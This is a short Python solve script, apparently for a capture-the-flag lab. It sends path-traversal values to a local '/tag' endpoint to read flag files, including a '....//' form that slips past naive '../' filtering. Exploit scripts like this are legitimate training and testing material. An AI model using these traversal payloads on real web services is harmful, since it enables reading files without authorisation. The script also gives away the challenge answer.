"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

for query in ({"file": "../office/handover.txt"}, {"file": "....//vault/valuables.txt", "copy": "vault"}):
    print(*re.findall(r"pwnlabs\{\w+\}", requests.get(sys.argv[1] + "/tag", params=query, timeout=10).text))
